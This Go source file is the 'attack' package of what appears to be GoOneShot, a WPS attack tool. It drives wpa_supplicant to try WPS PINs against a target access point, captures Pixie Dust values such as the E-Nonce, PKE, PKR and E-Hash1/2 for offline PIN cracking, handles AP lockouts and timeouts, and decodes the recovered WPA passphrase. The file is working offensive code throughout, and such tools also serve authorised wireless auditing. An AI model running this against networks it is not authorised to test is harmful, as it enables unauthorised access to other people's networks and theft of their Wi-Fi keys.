// Package attack wires wps/wpas/pixie/report into WPS attack scenarios.
package attack

import (
	"encoding/hex"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"GoOneShot/internal/pixie"
	"GoOneShot/internal/ui"
	"GoOneShot/internal/wpas"
	"GoOneShot/internal/wps"
)

// Companion is the main worker: drives wpa_supplicant and runs attacks.
type Companion struct {
	iface      string
	saveResult bool
	printDebug bool
	bssid      string
	essid      string

	tempdir    string
	tempconf   string
	socketFile string

	proc   *wpas.Process
	client *wpas.Client

	pixie      *pixie.Data
	status     *ConnectionStatus
	bruteforce *BruteforceStatus
	lockouts   int // consecutive WPS_LOCKED events (reset on non-lock result)

	sessionsDir string
	pixiewpsDir string
	reportsDir  string

	gen       *wps.Generator
	lastPwr   string
	pinList   []wps.SuggestedPin // extra PINs from --pinlist / embedded defaults

	wdog        *time.Timer
	wpsTimedOut atomic.Bool

	cleanupOnce sync.Once
}

// wpsTxTimeout bounds how long a single WPS transaction may make no progress
// (no WPS message exchanged) before it is aborted. It guards against APs that
// accept EAP but never start the WPS registration (external registrar
// disabled), and against flaky links that keep re-associating — both of which
// otherwise leave the reader blocked forever.
const wpsTxTimeout = 45 * time.Second

// New creates and initializes a Companion (starts wpa_supplicant).
func New(iface string, saveResult, printDebug, openwrt bool, bssid, essid string) (*Companion, error) {
	c := &Companion{
		iface:      iface,
		saveResult: saveResult,
		printDebug: printDebug,
		bssid:      bssid,
		essid:      essid,
		lastPwr:    "0",
	}

	var err error
	c.tempdir, err = os.MkdirTemp("", "oneshot")
	if err != nil {
		return nil, err
	}
	confFile, err := os.CreateTemp("", "*.conf")
	if err != nil {
		return nil, err
	}
	// OpenWrt's wpa_supplicant build rejects "update_config" and the "root"
	// group, so emit a minimal config there.
	if openwrt {
		fmt.Fprintf(confFile, "ctrl_interface=%s\nctrl_interface_group=0\n", c.tempdir)
	} else {
		fmt.Fprintf(confFile, "ctrl_interface=%s\nctrl_interface_group=root\nupdate_config=1\n", c.tempdir)
	}
	c.tempconf = confFile.Name()
	confFile.Close()

	ctrlPath := filepath.Join(c.tempdir, iface)
	if c.proc, err = wpas.Start(iface, c.tempconf, ctrlPath); err != nil {
		return nil, err
	}

	c.socketFile = filepath.Join(os.TempDir(), fmt.Sprintf("oneshot_%d", time.Now().UnixNano()))
	if c.client, err = wpas.DialUnixgram(c.socketFile, ctrlPath); err != nil {
		return nil, err
	}

	c.pixie = &pixie.Data{}
	c.status = &ConnectionStatus{}

	home, _ := os.UserHomeDir()
	c.sessionsDir = filepath.Join(home, ".OneShot", "sessions")
	c.pixiewpsDir = filepath.Join(home, ".OneShot", "pixiewps")
	cwd, _ := os.Getwd()
	c.reportsDir = filepath.Join(cwd, "reports")
	os.MkdirAll(c.sessionsDir, 0o755)
	os.MkdirAll(c.pixiewpsDir, 0o755)

	c.gen = wps.New()
	return c, nil
}

func explainWpasNotOkStatus(command, respond string) string {
	if strings.HasPrefix(command, "WPS_REG") || strings.HasPrefix(command, "WPS_PBC") {
		trimmed := strings.TrimSpace(respond)
		if trimmed == "UNKNOWN COMMAND" {
			return "It looks like your wpa_supplicant is compiled without WPS protocol support. " +
				"Please build wpa_supplicant with WPS support (\"CONFIG_WPS=y\")"
		}
	}
	return "Something went wrong — check out debug log"
}

// wpsConnection runs one WPS transaction, reading events from wpa_supplicant.
func (c *Companion) wpsConnection(bssid, pin string, pixiemode, pbcMode, verbose bool) {
	c.pixie.Clear()
	c.status.Clear()
	c.proc.CleanPipe()

	var cmd string
	if pbcMode {
		if bssid != "" {
			ui.Stepf("Starting WPS push button connection to %s…", bssid)
			cmd = "WPS_PBC " + bssid
		} else {
			ui.Stepf("Starting WPS push button connection…")
			cmd = "WPS_PBC"
		}
	} else {
		ui.Stepf("Trying PIN '%s'…", pin)
		cmd = "WPS_REG " + bssid + " " + pin
	}

	r, err := c.client.SendReceive(cmd)
	if err != nil {
		c.status.Status = "WPS_FAIL"
		if errors.Is(err, wpas.ErrCtrlTimeout) {
			ui.Warnf("wpa_supplicant did not reply to control command within %s", wpas.CtrlReadTimeout)
		} else {
			ui.Warnf("wpa_supplicant control socket error: %v", err)
		}
		return
	}
	if !wpas.IsOK(r) {
		c.status.Status = "WPS_FAIL"
		ui.Warnf("%s", explainWpasNotOkStatus(cmd, r))
		return
	}

	// Watchdog: abort the transaction if it makes no WPS progress within
	// wpsTxTimeout. The timer is reset on every real WPS step (see
	// resetWatchdog), so a healthy exchange is never cut off, while a stuck
	// EAP-identity loop or re-association storm is bounded instead of hanging.
	c.wpsTimedOut.Store(false)
	c.wdog = time.AfterFunc(wpsTxTimeout, func() {
		c.wpsTimedOut.Store(true)
		c.client.Send("WPS_CANCEL") // produces output so the reader unblocks
	})
	defer func() {
		c.wdog.Stop()
		c.wdog = nil
	}()

	// Ctrl-C sets Interrupted(); poll and cancel so ReadLine unblocks instead
	// of waiting for the full WPS/watchdog timeout.
	stopIntr := make(chan struct{})
	defer close(stopIntr)
	go func() {
		t := time.NewTicker(100 * time.Millisecond)
		defer t.Stop()
		for {
			select {
			case <-stopIntr:
				return
			case <-t.C:
				if Interrupted() {
					c.client.Send("WPS_CANCEL")
					return
				}
			}
		}
	}()

	target := strings.ToLower(bssid)
	for {
		if Interrupted() {
			c.status.Status = "INTERRUPTED"
			c.printWithIndicators("!", "Interrupted — aborting WPS transaction")
			break
		}
		line, ok := c.proc.ReadLine()
		if !ok {
			break
		}
		if verbose {
			fmt.Fprintln(os.Stderr, line)
		}
		c.applyEvent(wpas.Parse(line, c.iface, c.bssid, target, pbcMode), pixiemode)
		if c.status.Status == "WSC_NACK" ||
			c.status.Status == "GOT_PSK" ||
			c.status.Status == "WPS_FAIL" ||
			c.status.Status == "WPS_TIMEOUT" ||
			c.status.Status == "WPS_LOCKED" {
			break
		}
		if Interrupted() {
			c.status.Status = "INTERRUPTED"
			c.printWithIndicators("!", "Interrupted — aborting WPS transaction")
			break
		}
		if c.wpsTimedOut.Load() {
			c.status.Status = "WPS_TIMEOUT"
			c.printWithIndicators("!", fmt.Sprintf(
				"No WPS progress for %s — aborting (AP likely rejects external registrar)", wpsTxTimeout))
			break
		}
	}

	c.client.Send("WPS_CANCEL")
}

// resetWatchdog restarts the no-progress timer after a genuine WPS step.
func (c *Companion) resetWatchdog() {
	if c.wdog != nil {
		c.wdog.Reset(wpsTxTimeout)
	}
}

// applyEvent updates state and prints progress for an event.
func (c *Companion) applyEvent(ev wpas.Event, pixiemode bool) {
	switch ev.Type {
	case wpas.EvBuildingM:
		c.resetWatchdog()
		c.status.LastMMsg = ev.N
		c.printWithIndicators("*", fmt.Sprintf("Sending WPS Message M%d…", ev.N))
	case wpas.EvReceivedM:
		c.resetWatchdog()
		c.status.LastMMsg = ev.N
		c.printWithIndicators("*", fmt.Sprintf("Received WPS Message M%d", ev.N))
		if ev.N == 5 {
			ui.Successf("The first half of the PIN is valid")
		}
	case wpas.EvWSCNack:
		c.status.Status = "WSC_NACK"
		c.printWithIndicators("*", "Received WSC NACK")
		ui.Failf("Error: wrong PIN code")
	case wpas.EvENonce:
		c.resetWatchdog()
		c.pixie.ENonce = ev.Hex
		if pixiemode {
			ui.Pixief("E-Nonce: %s", ev.Hex)
		}
	case wpas.EvPKR:
		c.pixie.PKR = ev.Hex
		if pixiemode {
			ui.Pixief("PKR: %s", ev.Hex)
		}
	case wpas.EvPKE:
		c.pixie.PKE = ev.Hex
		if pixiemode {
			ui.Pixief("PKE: %s", ev.Hex)
		}
	case wpas.EvAuthKey:
		c.pixie.AuthKey = ev.Hex
		if pixiemode {
			ui.Pixief("AuthKey: %s", ev.Hex)
		}
	case wpas.EvEHash1:
		c.pixie.EHash1 = ev.Hex
		if pixiemode {
			ui.Pixief("E-Hash1: %s", ev.Hex)
		}
	case wpas.EvEHash2:
		c.pixie.EHash2 = ev.Hex
		if pixiemode {
			ui.Pixief("E-Hash2: %s", ev.Hex)
		}
	case wpas.EvNetworkKey:
		c.status.Status = "GOT_PSK"
		if b, err := hex.DecodeString(ev.Hex); err == nil {
			c.status.WpaPsk = string(b)
		}
	case wpas.EvScanning:
		c.status.Status = "scanning"
		c.printWithIndicators("*", "Scanning…")
	case wpas.EvWPSFail:
		if c.status.Status != "" {
			c.status.Status = "WPS_FAIL"
			ui.Failf("wpa_supplicant returned WPS-FAIL")
		}
	case wpas.EvWPSTimeout:
		c.status.Status = "WPS_TIMEOUT"
		c.printWithIndicators("!", "WPS-TIMEOUT: AP did not start WPS registration (no M1) — external registrar likely disabled")
	case wpas.EvWPSLocked:
		c.status.Status = "WPS_LOCKED"
		c.printWithIndicators("!", "AP has WPS locked")
	case wpas.EvAuthenticating:
		c.status.Status = "authenticating"
		if ev.SSID != "" {
			c.status.Essid = ev.SSID
		}
		c.printWithIndicators("*", "Authenticating…")
	case wpas.EvAuthenticated:
		c.printWithIndicators("*", "Authenticated")
	case wpas.EvAssociating:
		c.status.Status = "associating"
		if ev.SSID != "" {
			c.status.Essid = ev.SSID
		}
		c.printWithIndicators("*", "Associating with AP…")
	case wpas.EvAssociated:
		if c.status.Essid != "" {
			c.printWithIndicators("+", fmt.Sprintf("Associated with %s (ESSID: %s)", ev.BSSID, c.status.Essid))
		} else {
			c.printWithIndicators("+", fmt.Sprintf("Associated with %s", ev.BSSID))
		}
	case wpas.EvEapolStart:
		c.status.Status = "eapol_start"
		c.printWithIndicators("*", "Sending EAPOL Start…")
	case wpas.EvIdentityRequest:
		c.printWithIndicators("*", "Received Identity Request")
	case wpas.EvIdentityResponse:
		c.printWithIndicators("*", "Sending Identity Response…")
	case wpas.EvSignalSelf:
		c.lastPwr = ev.Signal
	case wpas.EvSelectedBSS:
		c.status.Bssid = ev.BSSID
		ui.Stepf("Selected AP: %s", ev.BSSID)
	case wpas.EvSignalOther:
		if ev.Noise != "" {
			ui.Infof("Current signal: %s, noise: %s", ui.Signal(ev.Signal), ev.Noise)
		} else {
			ui.Infof("Current signal: %s", ui.Signal(ev.Signal))
		}
	}
}

// indicatorKind maps the legacy single-char level to a semantic tag kind.
var indicatorKind = map[string]string{
	"*": ui.Step, "+": ui.Success, "-": ui.Fail,
	"!": ui.Warn, "i": ui.Info, "P": ui.Pixie,
}

// printWithIndicators prints a progress line prefixed with a semantic tag and,
// when known, the current signal level colored by strength.
func (c *Companion) printWithIndicators(level, msg string) {
	kind, ok := indicatorKind[level]
	if !ok {
		kind = ui.Step
	}
	sig := ""
	if c.lastPwr != "" && c.lastPwr != "0" {
		sig = " (" + ui.Signal(c.lastPwr) + ")"
	}
	fmt.Printf("%s%s %s\n", ui.Tag(kind), sig, msg)
}

// Cleanup releases resources (process, socket, temp files). Safe to call twice.
func (c *Companion) Cleanup() {
	c.cleanupOnce.Do(func() {
		if c.client != nil {
			c.client.Close()
			c.client = nil
		}
		if c.proc != nil {
			c.proc.Stop()
			c.proc = nil
		}
		if c.socketFile != "" {
			os.Remove(c.socketFile)
		}
		if c.tempdir != "" {
			os.RemoveAll(c.tempdir)
		}
		if c.tempconf != "" {
			os.Remove(c.tempconf)
		}
	})
}

// sleepInterruptible sleeps for d, returning true if the full duration elapsed
// and false if interrupted (user pressed Ctrl+C or the attack was stopped).
// Prints a short countdown every 10 s.
func (c *Companion) sleepInterruptible(d time.Duration) bool {
	remaining := int(d.Seconds())
	ticker := time.NewTicker(time.Second)
	defer ticker.Stop()
	for remaining > 0 {
		if Interrupted() {
			return false
		}
		<-ticker.C
		remaining--
		if remaining%10 == 0 || remaining == 0 {
			fmt.Printf("\r  %2ds…", remaining)
		}
	}
	fmt.Println()
	return true
}

